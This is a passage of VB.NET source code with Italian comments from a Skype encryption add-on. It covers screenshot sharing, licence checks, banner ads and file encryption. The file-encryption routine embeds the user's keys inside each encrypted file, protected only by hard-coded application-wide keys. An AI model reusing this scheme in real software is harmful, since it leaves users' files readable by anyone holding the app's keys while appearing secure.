                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                        "this feature is not currently enabled (Crypto Utilities) because your version of CryptoChat 4 Skype (" & My.Application.Info.Version.ToString & ") are discontinued: please, " & _
                        "upgrade it from: http://www.cryptochat4.com, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com")


                    Catch ex As Exception

                    End Try

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    Exit Sub



                Else


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    ' SE HA RISPOSTO FALSE , IL WS NON HA TROVATO IL NICK
                    ' SKYPE PER CUI MESSAGGIO DI FARMELO SAPERE!
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "There is a problem with your Crypto account. " & _
                    "Please, let the CryptoChat 4 team know by sending an " & _
                    "e-mail with your Crypto ID to " & _
                    "<email removed>, Thank you!", MsgBoxStyle.Critical)



                    ' RIABILITO I MENU DEL PRINT SCREEN
                    PrintScreenAndSendAFriendToolStripMenuItem1.Enabled = True
                    PrintScreenAndSendAFriendToolStripMenuItem.Enabled = True

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default



                    '' NON C'è CONNESSIONE LANCIA IL BANNER LOCALE
                    ''********************************************
                    'Try

                    '    address = _
                    '     My.Computer.FileSystem.CurrentDirectory & "\" & _
                    '     "banner_LOCAL.html"

                    '    ' lancia il browser
                    '    wbBanner.Navigate(New Uri(address))
                    '    wbBanner.Refresh()


                    'Catch ex1 As Exception

                    'End Try



                    Exit Sub

                    ' POTREBBE ESSERE ANCHE CHE :
                    '*************************
                    ' SE IL SERVER HA RISPOSTO FALSE ERRORE SU ACCOUNT ...

                    ' SI PUO REMMARE E LASCIAR CRYPTARE LO STESSO...VALUTARE!


                End If







                ' SE IL SERVER E' GIU LASCIA FUNZIONARE LE CRYPTO UTILITIES
            Else


                '....VA AVANTI

               
                

            End If




            



            ' cursore di default
            'Me.Cursor = System.Windows.Forms.Cursors.Default



            '' QUI MESSAGGIO CHE INFORMA UTENTE SE VUOLE INVIARE UN FILE CRYPTATO
            '' AL DESTINATARIO SELEZIONATO SULL'OCX CONTACT
            ''*********************************************************
            'Dim msg As String
            'Dim title As String
            'Dim style As MsgBoxStyle
            'Dim response As MsgBoxResult
            'msg = "You want to send a Print screen (your Desktop) to selected contact ? (" & SkypeUserSelected & ")"   ' Define message.
            'style = MsgBoxStyle.DefaultButton2 Or _
            '   MsgBoxStyle.Question Or MsgBoxStyle.YesNo
            'title = "Confirm Message"   ' Define title.
            '' Display message.
            'response = MsgBox(msg, style, title)


            'If response = MsgBoxResult.Yes Then   ' User chose Yes.

            '    '...va avanti

            'Else


            '    ' RIABILITO I MENU DEL PRINT SCREEN
            '    PrintScreenAndSendAFriendToolStripMenuItem1.Enabled = True
            '    PrintScreenAndSendAFriendToolStripMenuItem.Enabled = True

            '    ' cursore di default
            '    Me.Cursor = System.Windows.Forms.Cursors.Default


            '    ' esce
            '    Exit Sub


            'End If




            ' cursore clessidra
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor




            Try


                ' QUI RECUPERA TUTTE LE COORDINATE DEL DESKTOP
                ' A SECONDA DELLA RISOLUZIONE DELL'UTENTE
                '******************************************

                Dim Point As New Point(0, 0)

                Dim Rectangle As New Rectangle( _
                0, 0, _
                Screen.GetBounds(Point.Empty).Width, _
                Screen.GetBounds(Point.Empty).Height)


                Dim result As String
                ' LANCIA LA SUB CHE FA IL PRINTSCREEN E SALVA IMMAGINE
                ' IN DIR TEMPORANEA....
                '****************************************************
                result = CopyFromScreen(Point, Rectangle)


                If result <> "ESCI" Then




                    ' se i banner sono abilitati , li visualizza
                    If BannerAbilitati = "TRUE" Then


                        '********************
                        'setta address URL del banner corrispondente
                        ' alla pagina della CRYPTO  UTILITIES
                        address = _
                        "http://www.cryptochat4.com/skype/banner/banner_PRINTSCREEN.html"


                    Else


                        ' SE I BANNER SONO DISABILITATI,
                        ' PUNTA SOLO E SEMPRE AL BANNER_MY_NOSPOT
                        ' (SENZA PUBBLICITA') SUL SERVER 
                        '*************************************
                        address = _
                        "http://www.cryptochat4.com/skype/banner/banner_MY_NOSPOT.html"


                        'address = _
                        '"http://www.cryptochat4.com/skype/banner/banner_MY.html"



                    End If



                   

                    ' lancia il browser
                    wbBanner.Navigate(New Uri(address))



                    ' rivisualizza crypto per fare vedere pubblicità
                    Me.WindowState = FormWindowState.Normal

                    Me.Show()



                    ' QUESTA QUI SERVE POICHE' NON POSSO USARE IL CODICE
                    ' CHE RICHIEDE LA SELEZIONE DEL CONTATTO....
                    ' PERCHE' SE FACCIO PRINTSCREEN DA SYSTRAY MI FLESHA
                    ' LA FINESTRA DI CRYPTO CHE VIENE APERTA PER SELEZ IL CONTATTO:
                    ' E ANCHE PERCHE' TRA L'ALTRO NON SERVE POICHè IL PRINT
                    ' SCREEN NON E' CRYPTATO !!!!
                    '*****************************************************
                    ' APRE LA FINESTRA PER SCEGLIERE I CONTATTI
                    'A CUI INVIARE LO PRINTSCREEN
                    SendFileFriends.Show()


                    ' QUI MANDA DIRETTAMENTE ALL'UTENTE SELEZIONATO:
                    ' QUI NON LO USIAMO.....
                    'm_skype.Client.Focus()

                    'm_skype.Client.OpenFileTransferDialog( _
                    'SkypeUserSelected, _
                    'NomeDirUtente)


                    ' RIABILITO I MENU DEL PRINT SCREEN
                    PrintScreenAndSendAFriendToolStripMenuItem1.Enabled = True
                    PrintScreenAndSendAFriendToolStripMenuItem.Enabled = True

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default



                    ' SE HO PREMUTO ANNULLA NEL DIALOG DEL SALVATAGGIO
                    ' DEL PRINT SCREEN ...
                Else


                    ' RIABILITO I MENU DEL PRINT SCREEN
                    PrintScreenAndSendAFriendToolStripMenuItem1.Enabled = True
                    PrintScreenAndSendAFriendToolStripMenuItem.Enabled = True

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default



                End If



            Catch ex As Exception



                ' RIABILITO I MENU DEL PRINT SCREEN
                PrintScreenAndSendAFriendToolStripMenuItem1.Enabled = True
                PrintScreenAndSendAFriendToolStripMenuItem.Enabled = True




                ' rivisualizza crypto per fare vedere pubblicità
                Me.WindowState = FormWindowState.Normal

                Me.Show()

            End Try





            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default




        Catch ex As Exception


            ' RIABILITO I MENU DEL PRINT SCREEN
            PrintScreenAndSendAFriendToolStripMenuItem1.Enabled = True
            PrintScreenAndSendAFriendToolStripMenuItem.Enabled = True


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default







        End Try



 

    End Sub
 

     
    Private Sub CryptAFileAndSendAFriendToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles CryptAFileAndSendAFriendToolStripMenuItem.Click




        Try


            ' rivisualizza crypto per fare vedere pubblicità
            Me.WindowState = FormWindowState.Normal

            Me.Show()
            Me.Refresh()



            ' cursore CLESSIDRA
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor




            If IsWebAccessible() = True Then


                ' se i banner sono abilitati , li visualizza
                If BannerAbilitati = "TRUE" Then


                    '********************
                    'setta address URL del banner corrispondente
                    ' alla pagina della CRYPTO  UTILITIES
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_CRYPTAFILE.html"


                Else



                    ' SE I BANNER SONO DISABILITATI,
                    ' PUNTA SOLO E SEMPRE AL BANNER_MY_NOSPOT
                    ' (SENZA PUBBLICITA') SUL SERVER 
                    '*************************************
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_MY_NOSPOT.html"

                    'address = _
                    '"http://www.cryptochat4.com/skype/banner/banner_MY.html"



                End If

                


                ' lancia il browser
                wbBanner.Navigate(New Uri(address))


                ' cursore DEFAULT
                Me.Cursor = System.Windows.Forms.Cursors.Default


            Else





                ' INDIRIZZO LOCALE (BANNER LOCALE)
                '******************
                address = _
                My.Computer.FileSystem.CurrentDirectory & "\" & _
                "banner_LOCAL.html"

                ' lancia il browser
                wbBanner.Navigate(New Uri(address))
                wbBanner.Refresh()


                ' cursore DEFAULT
                Me.Cursor = System.Windows.Forms.Cursors.Default


            End If










            ' CONTROLLA SE HO SELEZIONATO UN CONTATTO
            '*******************************************************
            If AxSkypeContactList1.Selection.Count = 0 Then


                MsgBox("For Crypt a file, You MUST select a contact from the list on the left window !", MsgBoxStyle.Information)
                Exit Sub


            Else


                ' SE HO SELEZIONATO UN CONTATTO CONTROLLA CHE ESISTA
                ' LA CHIAVE
                '***********************************************

                ' SE L'ICONA DELLA CHIAVE E' ABILITATA VUOL
                ' DIRE CHE NON ESISTE CHIAVE PER CUI .....
                If tsbGeneratePK.Enabled = True Then


                    MsgBox("For Crypt a file, You MUST generate a Random Key for the selected contact !!!", MsgBoxStyle.Information)
                    Exit Sub


                    ' se la chiave è DISABILITATA
                Else


                    ' QUI DEVE VALUTARE SE E' UN CONTATTO SKYPE OUT
                    '*******************************************
                    If AxSkypeContactList1.Selection.Item(1).OnlineStatus = SKYPE4COMLib.TOnlineStatus.olsSkypeOut Then


                        MsgBox("For Crypt a file, You cannot select a Skype-Out contacts !!!", MsgBoxStyle.Information)
                        Exit Sub

                    End If


                End If

            End If




            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



            ' CONTROLLA AUTENTICAZIONE CRYPTO UTILITIES
            ' SOLO SE IL SERVER E' SU....
            '*******************************************
            If IsWebAccessible() = True Then





                Dim wsLFSendMail As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti 'wsLFSkypeCryptoChatSendMail.file_manager 'LFSoftwareMonitor.ScriviDatiSoftwareRemoti
                Dim risposta As String

                ' funzione che controlla se il valore di IE nel registro
                ' è cambiato: serve se ad ex un utente prima è sotto rete
                ' con proxy e poi va a casa con portatile dove non ce l'ha:
                ' il programma così riprende a funzionare in automatico
                '********************************************
                ProxyAbilitato = ControllaProxyAbilitato()


                risposta = wsLFSendMail.ControllaAbbonamentoCryptoUtility( _
                ProxyAbilitato, _
                ProxyUser, _
                ProxyPassword, _
                ProxyDominio, _
                ProxyHost, _
                ProxyPorta, _
                SkypeUserLoggedHandle, _
                My.Application.Info.Version.ToString)





                If risposta = "TRUE" Then


                    ' VA AVANTI ....


                ElseIf risposta = "LICENZA_SCADUTA" Then



                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "your subscription to Crypto Utilities expired: please, renew it from: " & _
                    "http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub

                ElseIf risposta = "LICENZA_DISABILITATA" Then


                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "this feature is not currently enabled (Crypto Utilities): please, " & _
                    "buy it from: http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub



                ElseIf risposta = "VERSIONE_DISMESSA" Then


                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                        "this feature is not currently enabled (Crypto Utilities) because your version of CryptoChat 4 Skype (" & My.Application.Info.Version.ToString & ") are discontinued: please, " & _
                        "upgrade it from: http://www.cryptochat4.com, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com")


                    Catch ex As Exception

                    End Try

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub


                    ' qui il webservice ha risposto FALSE per cui ha dato un 
                    ' errore
                Else


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    ' SE HA RISPOSTO FALSE , IL WS NON HA TROVATO IL NICK
                    ' SKYPE PER CUI MESSAGGIO DI FARMELO SAPERE!
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "There is a problem with your Crypto account. " & _
                    "Please, let the CryptoChat 4 team know by sending an " & _
                    "e-mail with your Crypto ID to " & _
                    "<email removed>, Thank you!", MsgBoxStyle.Critical)



                    '' NON C'è CONNESSIONE LANCIA IL BANNER LOCALE
                    ''********************************************
                    'Try

                    '    address = _
                    '     My.Computer.FileSystem.CurrentDirectory & "\" & _
                    '     "banner_LOCAL.html"

                    '    ' lancia il browser
                    '    wbBanner.Navigate(New Uri(address))
                    '    wbBanner.Refresh()


                    'Catch ex1 As Exception

                    'End Try



                    Exit Sub

                    ' POTREBBE ESSERE ANCHE CHE :
                    '*************************
                    'SE RISPONDE FALSE L'ACCOUNT HA DATO UN ERRORE

                    ' SI PUO REMMARE E LASCIAR CRYPTARE LO STESSO...VALUTARE!


                End If





                ' IL SERVER WEB E' GIU PER CUI FA FUNZIONARE
                ' UGUALMENTE LE CRYPTO UTILITIES ....
            Else



                ' va avanti senza fare il controllo delle licenze


            End If




            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default



            ' QUI MESSAGGIO CHE INFORMA UTENTE SE VUOLE INVIARE UN FILE CRYPTATO
            ' AL DESTINATARIO SELEZIONATO SULL'OCX CONTACT
            ' (SERVE PER PRENDERE LE CHIAVI E FISSARLE SUL CONTATTO SELEZIONA
            ' TO PER CRYPTARE IL FILE IN MODO CHE UTENTE ANCHE SE CAMBIA CONTATTO
            ' IL FILE VIENE CRUPTATO CORRETTAMENTE PER IL CONTATTO SELEZIONATO 
            'PRECEDENTEMENTE)
            '*********************************************************
            Dim msg As String
            Dim title As String
            Dim style As MsgBoxStyle
            Dim response As MsgBoxResult
            msg = "Do you want to send an encrypted file to the selected contact ? (" & SkypeUserSelected & ")"   ' Define message.
            style = MsgBoxStyle.DefaultButton2 Or _
               MsgBoxStyle.Question Or MsgBoxStyle.YesNo
            title = "Confirm Message"   ' Define title.
            ' Display message.
            response = MsgBox(msg, style, title)


            If response = MsgBoxResult.Yes Then   ' User chose Yes.

                '...va avanti

                ' FISSA LE CHIAVI PER UTENTE SELEZIONATO
                SelectedPublicKeyCryptaFile = SelectedPublicKey
                SelectedPrivateKeyCryptaFile = SelectedPrivateKey

            Else

                ' esce
                Exit Sub


            End If





            ' SE PASSA TUTTI I CONTROLLI ...PUO' ANDARE AVANTI!
            '*****************************************************


            ' disabilita i menu per fare cryptare solo un file alla volta
            CryptAFileAndSendAFriendToolStripMenuItem.Enabled = False
            CryptAFileAnsSendAFriendToolStripMenuItem.Enabled = False




            ' QUI INIZIA IL CODICE CHE CRYPTA IL FILE
            '****************************************

            ' PER PRIMA COSA APRIAMO OPEN DIALOG PER SCEGLIERE
            ' IL FILE DA CRYPTARE
            '*************************************************
            OpenFileDialogScegliFile.InitialDirectory = PathApplication & "\tmp"
            OpenFileDialogScegliFile.DefaultExt = "*.*"
            OpenFileDialogScegliFile.Filter = "ALL files (*.*) |*.*"




            ' SE HO PREMUTO CANCEL ESCO
            If OpenFileDialogScegliFile.ShowDialog = _
            Windows.Forms.DialogResult.Cancel Then


                ' RIABILITO I MENU DEL CRYPTA FILE
                CryptAFileAndSendAFriendToolStripMenuItem.Enabled = True
                CryptAFileAnsSendAFriendToolStripMenuItem.Enabled = True

                Exit Sub

            End If





            'SETTA IL NOME DEL FILE
            ' (SERVE NELLA FORM PER INVIARLO AL CONTATTO DESISERATO)
            PathENomeFileDaCryptare = OpenFileDialogScegliFile.FileName


            ' RECUPERA IL NOME FILE
            NomefileUtente = FROMDxTOSx_ReturnDx(PathENomeFileDaCryptare, "\")

            ' RECUPERA SOLO IL NOME DIR
            NomeDirUtente = Replace( _
            OpenFileDialogScegliFile.FileName, NomefileUtente, "")

            ' QUI TOGLIE IL \ IN FONDO
            NomeDirUtente = Microsoft.VisualBasic.Left(NomeDirUtente, _
            (Len(NomeDirUtente) - 1))




            '' LANCIA IL BWCRYPTA CHE CRYPTA
            'BWCrypta.RunWorkerAsync()

            'Exit Sub




            Dim risposta1 As String


            ' LANCIA LA FUNZIONE CHE CRYPTA IL FILE SEMPRE NELLA DIR TMP
            ' DI CRYPTO DENTRO A DOCUMENTI:
            ' SERVE PER RECUPERARE VISIVAMENTE SUBITO IL FILE CRYPTO
            ' APPENA CRYPTATO .....
            '***************************************************
            risposta1 = CryptaFile(PathENomeFileDaCryptare, NomefileUtente)


            If risposta1 <> "OK" Then

                MsgBox(risposta1, MsgBoxStyle.Critical)

                ' RIABILITO I MENU DEL CRYPTA FILE
                CryptAFileAndSendAFriendToolStripMenuItem.Enabled = True
                CryptAFileAnsSendAFriendToolStripMenuItem.Enabled = True


                ' cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default


                Exit Sub

            End If


            ' QUESTA NON SERVE PIU: INVIO AL CONTATTO SELEZIONATO !!!
            '*****************************************************
            ' QUI LANCIA LA SENDFILEFRIEND PER INVIARE
            ' IL FILE CRYPTATO AL DESTINATARIO.....
            '***********************************************
            'SendFileFriends.Show()


            m_skype.Client.Focus()




            ' QUI APRE SEMPRE LA DIR TMP DOVE VENGONO
            ' SALVATI TUTTI I FILE .CRYPTO:
            ' SERVE PER RECUPERARE VISIVAMENTE SUBITO IL FILE CRYPTO
            ' APPENA CRYPTATO .....
            '*******************************



            '' VECCHIO METODO: QUI APRE NELLA DIR SCELTA UTENTE:
            ''*****************************
            'm_skype.Client.OpenFileTransferDialog( _
            'SkypeUserSelected, _
            'NomeDirUtente)




            ' NUOVO METODO: APRE NELLA DIR TMP DOVE VENGONO SALVATI
            ' TUTTI I FILE .CRYPTO ....
            '**********************************************
            m_skype.Client.OpenFileTransferDialog( _
            SkypeUserSelected, _
            Trim(PathApplication) & "\tmp")





            ' RIABILITO I MENU DEL CRYPTA FILE
            CryptAFileAndSendAFriendToolStripMenuItem.Enabled = True
            CryptAFileAnsSendAFriendToolStripMenuItem.Enabled = True



            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default



        Catch ex As Exception

            'MsgBox(ex.ToString)


            ' RIABILITO I MENU DEL CRYPTA FILE
            CryptAFileAndSendAFriendToolStripMenuItem.Enabled = True
            CryptAFileAnsSendAFriendToolStripMenuItem.Enabled = True


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default



        End Try
       

 

    End Sub

    Public Function CryptaFile(ByVal PathENomeFileDaCryptare As String, _
    ByVal NomefileUtente As String) As String


        Try


            ' cursore clessidra
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor





            'RECUPERIAMO L'ESTENSIONE DEL FILE
            '(CI SERVE PER AGGIUNGERLA POI AL CORPO CRYPTATO DEL MESSAGGIO)
            '*************************************************************
            Dim strEstensioneFileDaCryptare As String

            strEstensioneFileDaCryptare = _
            FROMDxTOSx_ReturnDx(PathENomeFileDaCryptare, ".")




            '**************************************************************
            ' BLOCCO CHE CRIPTA STRINGA IN FILE
            '**************************************************************
            Dim objLFCrypto As New LFCrypto.SymmetricCryptography.Rijndael

            Dim msg As String
            Dim bytFileDaCryptare As Byte()
            Dim bytChiaviDaCryptare As Byte()
            Dim strEncMessageBytes As String
            Dim n As Integer



            Try

                ' LEGGIAMO TUTTI I BYTES DEL FILES E LI METTIAMO IN MATRICE
                '***********************************************************
                bytFileDaCryptare = IO.File.ReadAllBytes(PathENomeFileDaCryptare)


            Catch ex As Exception


                Return "File to Encrypt, not found !!!"


            End Try





            ' CANCELLA SE ESISTE IL FILE TEMPORANEO 1 CRYPTATO CHE
            ' POI SERVE PER GIUNTARE I BYTES DEL FILES + I BYTES DELLA CHIAVE
            '****************************************************************
            Try

                Kill(PathApplication & "\tmp\CryptoFilesTMP1.crypto")

            Catch ex As Exception

            End Try




            ' PRIMO FILE CRYPTATO: FILE TEMPORANEO 1 PER POI AGGIUNGERE 
            ' IL DELIMITATORE E I BYTES DELLA CHIAVE 
            '**********************************************************
            msg = objLFCrypto.EncryptFileFromBytes(bytFileDaCryptare, _
            PathApplication & "\tmp\CryptoFilesTMP1.crypto", _
            SelectedPublicKeyCryptaFile & SelectedPrivateKeyCryptaFile)



            If msg <> "OK" Then

                Return msg

            End If





            ' QUI CREA IL FILE TEMPORANEO 3 CRYPTATO DELLE CHIAVI UTILIZZATE
            ' PER CRYPTARE IL FILE: TALE FILE E' CRYPTATO CON LA 1° CHIAVE
            ' DI CRYPTO PER CRYPTARE I FILES (KeyCryptoChat4Skype4Files1)
            '*************************************************************

            ' PRIMA BISOGNA LEGGERE LE 2 CHIAVI E CREARE UN UNICO FILE
            ' CONTENENTE CHIAVE PUBBLICA E PRIVATA
            '*****************************************
            Try

                Dim strUsersKeys As String

                strUsersKeys = SelectedPublicKeyCryptaFile & SelectedPrivateKeyCryptaFile


                ' SALVA UNICO FILE TEMPORANEO POI DA CANCELLARE
                '**********************************************
                IO.File.WriteAllText( _
                PathApplication & "\tmp\CryptoFilesTMP2.crypto", _
                strUsersKeys)


            Catch ex As Exception


                Return ex.ToString


            End Try



            ' POI BISOGNA LEGGERE I BYTES DEL FILE TEMPORANEO CONTENENTE PUB+PRIV
            '*******************************************************************
            bytChiaviDaCryptare = IO.File.ReadAllBytes( _
            PathApplication & "\tmp\CryptoFilesTMP2.crypto")



            ' CANCELLIAMO IL FILE TEMPORANEO
            '********************************
            Try

                Kill( _
                PathApplication & "\tmp\CryptoFilesTMP2.crypto")

            Catch ex As Exception

            End Try



            ' CANCELLIAMO SE ESISTE IL FILE CRYPTATO TEMPORANEO DELLE CHIAVI
            '********************************
            Try

                Kill( _
                PathApplication & "\tmp\CryptoFilesTMP3.crypto")

            Catch ex As Exception

            End Try


            ' E CRYPTARLO IN BYTES CON LA KeysCryptoChat4Skype4Files1
            '**********************************************************
            msg = objLFCrypto.EncryptFileFromBytes(bytChiaviDaCryptare, _
            PathApplication & "\tmp\CryptoFilesTMP3.crypto", _
            KeysCryptoChat4Skype4Files1)



            If msg <> "OK" Then

                Return msg

            End If



            ' ORA DEVE LEGGERE IL FILE CRYPTATO DELLE CHIAVI
            '***************************************************************
            Dim strChiaviCryptate As String

            strChiaviCryptate = IO.File.ReadAllText( _
            PathApplication & "\tmp\CryptoFilesTMP3.crypto", _
            System.Text.Encoding.Default)



            ' CANCELLARE TALE FILE TEMPORANEO TMP3
            '*****************************************
            Try
                Kill(PathApplication & "\tmp\CryptoFilesTMP3.crypto")

            Catch ex As Exception

            End Try



            ' ...E AGGIUNGERLO AL FILE TMP1 IN FONDO COME ABBIAMO FATTO PRIMA
            ' CON IL DELIMITATORE
            '*****************************************
            Try


                ' RILEGGO IL FILE CRYPTATO CON IL DELIMITATORE E GLI AGGIUNGO
                ' MANUALMENTE (GIUNZIONE DI STRINGHE) I DATI CRYPTATI DELLE
                ' CHIAVI
                '*********************************************************
                Dim strFileTMP1 As String


                strFileTMP1 = IO.File.ReadAllText( _
                PathApplication & "\tmp\CryptoFilesTMP1.crypto", _
                System.Text.Encoding.Default)


                ' CANCELLARE TALE FILE TEMPORANEO TMP1
                '*****************************************
                Try
                    Kill(PathApplication & "\tmp\CryptoFilesTMP1.crypto")

                Catch ex As Exception

                End Try



                ' QUI GIUNTA: 
                '***************
                ' 1° STRINGA (bytes file) + "." (punto per potere poi riprenderla
                ' in fase di decrypt) + ESTENSIONEFILE + DELIMITATORE + 
                ' 2° STRINGA (chiavi)
                '******************************************
                strFileTMP1 = strFileTMP1 & "." & strEstensioneFileDaCryptare & _
                strDelimitatoreFiles & strChiaviCryptate

 


                Dim bytFileTMP1 As Byte()


                ' CONVERTE LA STRINGA IN BYTES.....
                bytFileTMP1 = _
                System.Text.Encoding.Default.GetBytes( _
                strFileTMP1)



                ' SCRIVE I BYTES DEL FILE FINALE DA CRYPTARE NUOVAMENTE
                ' CON LA 2° CHIAVE DI CRYPTO 
                '(RICREA IL FILE FINALE provaCryptoFilesTMP1 DA RICRIPTARE)
                '***************************************
                IO.File.WriteAllBytes( _
                PathApplication & "\tmp\CryptoFilesTMP1.crypto", _
                bytFileTMP1)




            Catch ex As Exception

                Return ex.ToString



            End Try





            ' A QUESTO PUNTO LEGGE TUTTI I BYTES DAL FILE TMP1 (CONTENENTE
            ' I BYTES DEL FILE, IL DELIMITATORE E I BYTES DELLA CHIAVE
            ' CRYPTATI CON LA MIA PRIMA CHIAVE KeysCryptoChat4Skype4Files1
            '****************************************************************
            Dim bytFileFinale As Byte()

            bytFileFinale = IO.File.ReadAllBytes( _
           PathApplication & "\tmp\CryptoFilesTMP1.crypto")



            ' CANCELLARE TALE FILE TEMPORANEO TMP1
            '*****************************************
            Try
                Kill(PathApplication & "\tmp\CryptoFilesTMP1.crypto")

            Catch ex As Exception

            End Try



            Dim NomeFileUtenteSenzaEstensione, EstensioneNomeFileUtente As String

            ' RECUPERA ESTENSIONE NOME FILE...
            EstensioneNomeFileUtente = _
            FROMDxTOSx_ReturnDx(NomefileUtente, ".")


            ' RECUPR SOLO NOME FILE
            NomeFileUtenteSenzaEstensione = Microsoft.VisualBasic.Left( _
            NomefileUtente, _
           (Len(NomefileUtente) - Len(EstensioneNomeFileUtente) - 1))
 


            ' CANCELLA SE ESISTE IL FILE .CRYPTO VECCHIO
            '****************************************************************
            Try

                Kill(NomeDirUtente & "\" & _
                NomeFileUtenteSenzaEstensione & "_CRYPTO.crypto")

            Catch ex As Exception

            End Try




            ' E RICRYPTA IL TUTTO CON LA MIA 2° CHIAVE (KeysCryptoChat4Skype4Files2)
            ' (QUESTO PER NON VISUALIZZARE IL DELIMITATORE)
            ' CREANDO IL FILE FINALE CRYPTATO
            ' (SEMPRE NELLA DIR TMP DI CRYPTO:
            ' SERVE PER RECUPERARE VISIVAMENTE SUBITO IL FILE CRYPTO
            ' APPENA CRYPTATO .....
            '******************************************************
            'msg = objLFCrypto.EncryptFileFromBytes(bytFileFinale, _
            '      NomeDirUtente & "\" & _
            '    NomeFileUtenteSenzaEstensione & "_CRYPTO.crypto", _
            '      KeysCryptoChat4Skype4Files2)


            msg = objLFCrypto.EncryptFileFromBytes(bytFileFinale, _
                   PathApplication & "\tmp\" & _
                NomeFileUtenteSenzaEstensione & "_CRYPTO.crypto", _
                  KeysCryptoChat4Skype4Files2)



            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default



            Return "OK"



        Catch ex1 As Exception


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default


            Return "KO"


        End Try








    End Function

    Public Function DecryptaFile(ByVal PathENomeFileDaDecryptare As String, _
    ByVal NomefileUtente As String) As String



        Try


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



            '**************************************************************
            ' BLOCCO CHE DECRIPTA
            '**************************************************************
            Dim objLFCrypto As New LFCrypto.SymmetricCryptography.Rijndael

            Dim bytFileCryptatoFinale As Byte()


            ' LEGGE E DECRYPTA I BYTES DEL FILE CRYPTATO 
            ' (con la mia 2° chiave KeysCryptoChat4Skype4Files2)
            '**********************************************
            bytFileCryptatoFinale = objLFCrypto.DecryptFileFromBytes( _
            PathENomeFileDaDecryptare, _
            KeysCryptoChat4Skype4Files2)


            If bytFileCryptatoFinale Is Nothing Then

                Return "The .crypto file not exist !"

            End If



            ' SCRIVE UN FILE TEMPORANEO DEL FILE FINALE DECRYPTATO CON
            ' LA MIA 2° CHIAVE (KeysCryptoChat4Skype4Files2) PER POI POTERLO
            ' LEGGERE E ISOLARE I BYTES DEL FILES TRAMITE IDENTIFICATORE
            '************************************************************
            IO.File.WriteAllBytes( _
            PathApplication & "\tmp\CryptoFilesTMP4.crypto", _
            bytFileCryptatoFinale)


            ' LEGGE IL FILE DECRYPTATO CON MIA 2° CHIAVE PER ISOLARE
            ' I BYTES DEL FILE TRAMITE DELIMITATORE...
            '*******************************************
            Dim strFileDecryptato1 As String
            Dim strBytesDaDecryptareConChiaviUtente As String
            Dim strBytesDaDecryptareConPrimaChiaveCrypto As String
            Dim strBytesDaDecryptareChiaviUtenteConSecondaChiaveCrypto As String


            strFileDecryptato1 = IO.File.ReadAllText( _
            PathApplication & "\tmp\CryptoFilesTMP4.crypto", _
           System.Text.Encoding.Default)





            ' CANCELLA IL FILE TEMPORANEO 4
            Try

                Kill(PathApplication & "\tmp\CryptoFilesTMP4.crypto")

            Catch ex As Exception

            End Try



            ' ISOLA I BYTES DEL FILE DA DECRYPTARE CON CHIAVI UTENTE
            '(DEVE FARE DA SX A DX POICHE' E' MOLTO PIU' VELOCE ESSENDO
            ' IN FONDO SOLO I CIRCA 2000 BYTES DELLE CHIAVI)
            '********************************************************

            Dim strParteDiSinistraConEstensione, strParteDiSinistra, _
            strParteDiDestra, strEstensione As String


            ' QUESTA STRINGA MI SERVE PIU SOTTO NEL CODICE PER 
            ' DECRYPTARE LE CHIAVI
            '*******************************************************
            strParteDiDestra = _
            FROMDxTOSx_ReturnDx(strFileDecryptato1, _
            strDelimitatoreFiles)

